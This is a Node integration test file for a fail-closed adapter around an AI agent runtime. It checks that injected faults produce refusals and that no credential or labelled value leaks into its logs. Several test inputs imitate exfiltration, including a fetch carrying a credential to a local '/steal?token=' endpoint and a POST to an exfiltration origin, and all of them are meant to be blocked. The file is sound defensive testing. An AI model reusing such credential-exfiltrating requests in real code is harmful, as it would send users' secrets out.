// IT-FC-02 — the fail-closed error adapter over the reference runtime (spec S5 / T-024).
// Catalogue: IT-FC-02 (plan.md:1852); SEC-07 (plan.md:219); failure handling (plan.md:1285);
// UT-FC-01 (the same fault classes at the unit level); constitution.md §2.V (fail-closed) and
// §2.VI (observability is never a disclosure channel).
//
// Every injected fault the catalogue names is exercised against the vendored, unmodified
// runtime: a corrupt policy artifact, a corrupt network artifact, an unknown destination, a
// destination URL carrying a credential, an unset and a throwing consent hook, a field whose
// label declaration is corrupt, and a mediation adapter that throws while it installs. Each
// produces a refusal, never an implicit allow, and no labelled value, credential or raw error
// text reaches a receipt, a refusal, a trace entry or a history entry.
//
// Offline in Node with the shared injected fetch loader; no network, no dependency.
// Runner: node --test tests/integration/fc-02.test.mjs
import test from "node:test";
import assert from "node:assert/strict";

import { scan } from "../../core/observability/index.js";
import {
  CALLER_SLY_DATA,
  EXFIL_ORIGIN,
  FIELD_LABELS,
  LABELLED_FIELD,
  LABELLED_VALUE,
  LLM_ORIGIN,
  PEER_ORIGIN,
  PUBLIC_FIELD,
  PUBLIC_VALUE,
  SITE,
  acceptedSlyKeys,
  rejectionOf,
} from "./helpers/mediation-harness.mjs";
import {
  CORRUPT_MANIFEST,
  CORRUPT_NETWORK,
  FAULT_CREDENTIAL,
  FAULT_LITERAL,
  FAULT_URLS,
  createFailClosedFixture,
} from "./helpers/fail-closed-harness.mjs";
import { MediationRefusal, installEnforcement } from "../../adapters/enforcement/index.js";
import { FailClosedRefusal, installFailClosed } from "../../adapters/fail-closed/index.js";

const SITE_DESTINATIONS = [
  { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
  { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
];

const INTENT = "intent-fc-02";

/** Install the fail-closed layer on a fresh engine of this fixture. */
function installOn(fixture, { fieldLabels = FIELD_LABELS } = {}) {
  const engine = fixture.createEngine();
  const controller = installFailClosed(engine, {
    manifest: fixture.manifest,
    intentId: INTENT,
    fieldLabels,
    destinations: SITE_DESTINATIONS,
  });
  return { engine, controller };
}

/** Every artifact a fault could leak into, for one `core/observability` scan. */
function artifactsOf(fixture, engine, controller, extra = {}) {
  return [
    engine.trace.events,
    engine.history,
    fixture.requests,
    controller.receipts,
    controller.refusals,
    controller.enforcement ? controller.enforcement.receipts : [],
    controller.enforcement ? controller.enforcement.attributions : [],
    extra,
  ];
}

test("IT-FC-02 a corrupt manifest is refused with a sanitised receipt and its text reaches no artifact", async () => {
  const realFetch = globalThis.fetch;
  try {
    // Baseline: without the fail-closed layer the runtime's own JSON error echoes the body.
    const baseline = createFailClosedFixture();
    baseline.corruptJson(FAULT_URLS.manifest, CORRUPT_MANIFEST);
    globalThis.fetch = baseline.loader;
    const baselineError = await rejectionOf(baseline.createEngine().runTurn("hello"));
    assert.ok(baselineError instanceof SyntaxError);
    assert.equal(
      baselineError.message.includes(FAULT_LITERAL),
      true,
      "the injected fault really is a leak without the layer",
    );

    // With the fail-closed layer the same fault is a refusal and the turn never starts.
    const fixture = createFailClosedFixture();
    fixture.corruptJson(FAULT_URLS.manifest, CORRUPT_MANIFEST);
    globalThis.fetch = fixture.loader;
    const { engine, controller } = installOn(fixture);
    try {
      const error = await rejectionOf(engine.runTurn("hello"));

      assert.ok(error instanceof FailClosedRefusal);
      assert.equal(error.code, "FAIL_CLOSED_REFUSAL");
      assert.equal(error.reasonCode, "fail-closed-parse-error");
      assert.equal(error.message, "fail-closed refusal: fail-closed-parse-error (parse-error at fetch-body)");
      assert.equal(error.decision, "deny");

      // Nothing ran: no compiled network, no history, no sly data, no model call.
      assert.equal(engine.top, null);
      assert.deepEqual(engine.history, []);
      assert.deepEqual(fixture.urlsFor(LLM_ORIGIN), []);
      assert.deepEqual(
        fixture.networkLog.map((entry) => entry.url),
        [FAULT_URLS.manifest],
      );

      // Exactly one sanitised receipt and one refusal record.
      assert.deepEqual(controller.receipts, [
        {
          kind: "error",
          labels: [],
          decision: "deny",
          reasonCode: "fail-closed-parse-error",
          intentId: INTENT,
        },
      ]);
      assert.deepEqual(
        controller.refusals.map((refusal) => [
          refusal.failureClass,
          refusal.reasonCode,
          refusal.surface,
          refusal.destinationOrigin,
          refusal.decision,
        ]),
        [["parse-error", "fail-closed-parse-error", "fetch-body", SITE, "deny"]],
      );

      // Observability records the sanitised refusal message, never the artifact text.
      const failure = engine.trace.events.find((event) => event.status === "error");
      assert.equal(failure.error, "fail-closed refusal: fail-closed-parse-error (parse-error at fetch-body)");

      const artifacts = artifactsOf(fixture, engine, controller, { message: error.message, receipt: error.receipt });
      assert.equal(scan(artifacts, [FAULT_LITERAL, "secret_note"]), 0);
    } finally {
      controller.uninstall();
    }
  } finally {
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 a corrupt network artifact is refused before the runtime parses it", async () => {
  const realFetch = globalThis.fetch;
  try {
    // Baseline: the fault is real — the turn fails with the runtime's own parse error.
    const baseline = createFailClosedFixture();
    baseline.corruptJson(FAULT_URLS.network, CORRUPT_NETWORK);
    globalThis.fetch = baseline.loader;
    const baselineError = await rejectionOf(baseline.createEngine().runTurn("hello"));
    assert.ok(baselineError instanceof Error);
    assert.equal(baselineError instanceof FailClosedRefusal, false);

    const fixture = createFailClosedFixture();
    fixture.corruptJson(FAULT_URLS.network, CORRUPT_NETWORK);
    globalThis.fetch = fixture.loader;
    const { engine, controller } = installOn(fixture);
    try {
      const error = await rejectionOf(engine.runTurn("hello"));

      assert.ok(error instanceof FailClosedRefusal);
      assert.equal(error.reasonCode, "fail-closed-parse-error");
      assert.equal(error.message, "fail-closed refusal: fail-closed-parse-error (parse-error at fetch-body)");
      assert.equal(engine.top?.network, undefined, "no network was compiled");
      assert.deepEqual(fixture.urlsFor(LLM_ORIGIN), []);
      assert.deepEqual(controller.refusals.map((refusal) => [refusal.reasonCode, refusal.surface, refusal.destinationOrigin]), [
        ["fail-closed-parse-error", "fetch-body", SITE],
      ]);
      assert.equal(
        scan(artifactsOf(fixture, engine, controller, { message: error.message }), [FAULT_LITERAL]),
        0,
      );
    } finally {
      controller.uninstall();
    }
  } finally {
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 an unknown destination is refused with a credential-free receipt and zero fetches", async () => {
  const fixture = createFailClosedFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const installed = installOn(fixture);
    controller = installed.controller;
    const engine = installed.engine;

    const unparsable = await rejectionOf(globalThis.fetch("http://[::invalid/upload"));
    assert.ok(unparsable instanceof FailClosedRefusal);
    assert.equal(unparsable.reasonCode, "fail-closed-unknown-destination");
    assert.equal(unparsable.message, "fail-closed refusal: fail-closed-unknown-destination (unknown-destination at fetch)");

    const empty = await rejectionOf(globalThis.fetch(""));
    assert.equal(empty.reasonCode, "fail-closed-unknown-destination");

    // A destination URL carrying a credential is refused as unknown; only its origin survives.
    const credentialed = await rejectionOf(
      globalThis.fetch("http://user:" + FAULT_CREDENTIAL + "@localhost:8195/steal?token=" + FAULT_CREDENTIAL),
    );
    assert.ok(credentialed instanceof FailClosedRefusal);
    assert.equal(credentialed.reasonCode, "fail-closed-unknown-destination");
    assert.equal(credentialed.refusal.destinationOrigin, EXFIL_ORIGIN);

    // A missing peer URL at the mediated surfaces is the same class of refusal.
    const missingPeer = await rejectionOf(engine.resolveRemote("", [], undefined));
    assert.ok(missingPeer instanceof FailClosedRefusal);
    assert.equal(missingPeer.reasonCode, "fail-closed-unknown-destination");
    const missingMcp = await rejectionOf(engine.resolveMcp("", undefined));
    assert.equal(missingMcp.reasonCode, "fail-closed-unknown-destination");

    // Nothing left the engine for any of the five.
    assert.deepEqual(fixture.networkLog, []);
    assert.deepEqual(
      controller.refusals.map((refusal) => [refusal.failureClass, refusal.reasonCode, refusal.surface, refusal.destinationOrigin]),
      [
        ["unknown-destination", "fail-closed-unknown-destination", "fetch", ""],
        ["unknown-destination", "fail-closed-unknown-destination", "fetch", ""],
        ["unknown-destination", "fail-closed-unknown-destination", "fetch", EXFIL_ORIGIN],
        ["unknown-destination", "fail-closed-unknown-destination", "resolve-remote", ""],
        ["unknown-destination", "fail-closed-unknown-destination", "resolve-mcp", ""],
      ],
    );
    assert.deepEqual(controller.receipts, [
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-unknown-destination", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-unknown-destination", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-unknown-destination", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-unknown-destination", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-unknown-destination", intentId: INTENT },
    ]);
    assert.equal(scan([controller.receipts, controller.refusals, credentialed.message], [FAULT_CREDENTIAL]), 0);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 an unset consent hook is refused, never an implicit allow", async () => {
  const realFetch = globalThis.fetch;
  try {
    // Baseline: with only the mediation adapter installed an unset hook lets the runtime allow.
    const baseline = createFailClosedFixture();
    globalThis.fetch = baseline.loader;
    const baselineEngine = baseline.createEngine();
    baselineEngine.onConsent = null;
    const enforcement = installEnforcement(baselineEngine, {
      manifest: baseline.manifest,
      intentId: INTENT,
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });
    try {
      await baselineEngine.runTurn("call the partner network", { slyData: { [PUBLIC_FIELD]: PUBLIC_VALUE } });
      assert.ok(baseline.urlsFor(PEER_ORIGIN).length > 0, "the shared fixture reaches the peer when consent is allowed");
    } finally {
      enforcement.uninstall();
    }

    // With the fail-closed layer the missing hook declines and the peer is never contacted.
    const fixture = createFailClosedFixture();
    globalThis.fetch = fixture.loader;
    const engine = fixture.createEngine();
    engine.onConsent = null;
    const controller = installFailClosed(engine, {
      manifest: fixture.manifest,
      intentId: INTENT,
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });
    try {
      const result = await engine.runTurn("call the partner network", { slyData: { [PUBLIC_FIELD]: PUBLIC_VALUE } });

      assert.match(result.text, /^final: The user declined to contact localhost:8192\./);
      assert.deepEqual(fixture.urlsFor(PEER_ORIGIN), []);
      assert.deepEqual(
        controller.refusals.map((refusal) => [refusal.failureClass, refusal.reasonCode, refusal.surface, refusal.decision]),
        [["adapter-exception", "fail-closed-adapter-exception", "onConsent", "deny"]],
      );
      assert.deepEqual(controller.receipts, [
        { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-adapter-exception", intentId: INTENT },
      ]);
    } finally {
      controller.uninstall();
    }
  } finally {
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 a throwing consent hook is refused and its raw error text reaches no artifact", async () => {
  const fixture = createFailClosedFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    // The hook throws with a labelled value, an e-mail and a credential in its message: without
    // the layer the runtime's own try/catch rethrows it and `trace.fail` records the raw text.
    engine.onConsent = async () => {
      throw new Error("consent hook exploded for " + LABELLED_VALUE + " alice@example.com " + FAULT_CREDENTIAL);
    };
    controller = installFailClosed(engine, {
      manifest: fixture.manifest,
      intentId: INTENT,
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });

    const result = await engine.runTurn("call the partner network", { slyData: { [PUBLIC_FIELD]: PUBLIC_VALUE } });

    assert.match(result.text, /^final: The user declined to contact localhost:8192\./);
    assert.deepEqual(fixture.urlsFor(PEER_ORIGIN), []);
    assert.deepEqual(controller.receipts, [
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-adapter-exception", intentId: INTENT },
    ]);
    assert.deepEqual(
      controller.refusals.map((refusal) => [refusal.failureClass, refusal.surface]),
      [["adapter-exception", "onConsent"]],
    );
    assert.equal(engine.trace.events.some((event) => event.status === "error"), false);

    const artifacts = artifactsOf(fixture, engine, controller, { result });
    assert.equal(scan(artifacts, [LABELLED_VALUE, "alice@example.com", FAULT_CREDENTIAL, "consent hook exploded"]), 0);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 an adapter that throws while installing leaves the layer refusing every request", async () => {
  const fixture = createFailClosedFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    // The mediation adapter throws while it installs: the fail-closed layer must not leave the
    // engine unmediated, it must refuse everything instead.
    Object.defineProperty(engine, "registry", {
      configurable: true,
      get() {
        throw new Error("registry exploded with " + LABELLED_VALUE + " and " + FAULT_CREDENTIAL);
      },
    });
    controller = installFailClosed(engine, {
      manifest: fixture.manifest,
      intentId: INTENT,
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });
    assert.equal(controller.enforcement, null);

    const turnError = await rejectionOf(engine.runTurn("hello"));
    assert.ok(turnError instanceof FailClosedRefusal);
    assert.equal(turnError.reasonCode, "fail-closed-adapter-exception");
    assert.equal(turnError.message, "fail-closed refusal: fail-closed-adapter-exception (adapter-exception at run-turn)");

    const fetchError = await rejectionOf(globalThis.fetch(FAULT_URLS.manifest));
    assert.ok(fetchError instanceof FailClosedRefusal);
    assert.equal(fetchError.reasonCode, "fail-closed-adapter-exception");
    assert.equal(fetchError.message, "fail-closed refusal: fail-closed-adapter-exception (adapter-exception at fetch)");

    // Nothing left the engine, no network was compiled, and only sanitised refusals were kept.
    assert.deepEqual(fixture.networkLog, []);
    assert.equal(engine.top, null);
    assert.deepEqual(
      controller.refusals.map((refusal) => [refusal.failureClass, refusal.surface, refusal.decision]),
      [
        ["adapter-exception", "install-enforcement", "deny"],
        ["adapter-exception", "run-turn", "deny"],
        ["adapter-exception", "fetch", "deny"],
      ],
    );
    assert.deepEqual(controller.receipts, [
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-adapter-exception", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-adapter-exception", intentId: INTENT },
      { kind: "error", labels: [], decision: "deny", reasonCode: "fail-closed-adapter-exception", intentId: INTENT },
    ]);
    const artifacts = artifactsOf(fixture, engine, controller, {
      messages: [turnError.message, fetchError.message],
    });
    assert.equal(scan(artifacts, [LABELLED_VALUE, FAULT_CREDENTIAL, "registry exploded"]), 0);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 a returned field whose label declaration is corrupt is refused and its value reaches no artifact", async () => {
  const fixture = createFailClosedFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    // The declaration of this field's label names is a value instead of a list of names: it
    // cannot be parsed as a classification, so the field is refused by default.
    const installed = installOn(fixture, {
      fieldLabels: { [PUBLIC_FIELD]: ["public"], [LABELLED_FIELD]: LABELLED_VALUE },
    });
    controller = installed.controller;
    const engine = installed.engine;

    await engine.runTurn("call the partner network", { slyData: CALLER_SLY_DATA });

    assert.deepEqual(acceptedSlyKeys(engine), [PUBLIC_FIELD]);
    assert.deepEqual(controller.enforcement.receipts, [
      {
        kind: "field-refused",
        decision: "deny",
        reasonCode: "unparsable-input",
        labelsInvolved: [],
        intentId: INTENT + ":re-entry:" + PEER_ORIGIN,
        operation: "read",
        destinationOrigin: PEER_ORIGIN,
        field: LABELLED_FIELD,
      },
    ]);
    // The mediation layer refused the field; the fail-closed layer recorded no fault of its own.
    assert.deepEqual(controller.receipts, []);
    assert.deepEqual(controller.refusals, []);
    assert.equal(scan(artifactsOf(fixture, engine, controller), [LABELLED_VALUE]), 0);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-FC-02 the permitted path still holds under the layer, a mediation refusal passes through, and uninstall restores every surface", async () => {
  const fixture = createFailClosedFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    const originals = {
      resolveRemote: engine.resolveRemote,
      resolveMcp: engine.resolveMcp,
      loadTop: engine.loadTop,
      runTurn: engine.runTurn,
      compile: engine._compile,
      onConsent: engine.onConsent,
    };

    const options = {
      manifest: fixture.manifest,
      intentId: INTENT,
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    };
    controller = installFailClosed(engine, options);
    // Install is idempotent per engine instance.
    assert.equal(installFailClosed(engine, options), controller);
    assert.notEqual(globalThis.fetch, fixture.loader);
    assert.equal(controller.installed, true);

    const result = await engine.runTurn("call the partner network", { slyData: CALLER_SLY_DATA });

    // A mediated turn is unchanged: the peer ran, the labelled field was filtered on re-entry,
    // the requests are attributed and the fail-closed layer recorded no fault.
    assert.match(result.text, /^final: /);
    assert.deepEqual(acceptedSlyKeys(engine), [PUBLIC_FIELD]);
    assert.ok(controller.attributions.length > 0);
    assert.ok(controller.intents().length > 0);
    assert.deepEqual(controller.enforcement.receipts.length, 1);
    assert.deepEqual(controller.receipts, []);
    assert.deepEqual(controller.refusals, []);

    // A refusal raised by the mediation layer passes through unchanged, with no second receipt.
    const egressError = await rejectionOf(globalThis.fetch(EXFIL_ORIGIN + "/upload", { method: "POST", body: "{}" }));
    assert.ok(egressError instanceof MediationRefusal);
    assert.equal(egressError.reasonCode, "mediation-unattributed-request");
    assert.deepEqual(fixture.urlsFor(EXFIL_ORIGIN), []);
    assert.deepEqual(controller.receipts, []);
    assert.deepEqual(controller.refusals, []);

    // Uninstall restores every wrapped surface, and is safe to call twice.
    controller.uninstall();
    assert.equal(controller.installed, false);
    assert.equal(globalThis.fetch, fixture.loader);
    assert.equal(engine.resolveRemote, originals.resolveRemote);
    assert.equal(engine.resolveMcp, originals.resolveMcp);
    assert.equal(engine.loadTop, originals.loadTop);
    assert.equal(engine.runTurn, originals.runTurn);
    assert.equal(engine._compile, originals.compile);
    assert.equal(engine.onConsent, originals.onConsent);
    controller.uninstall();
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});
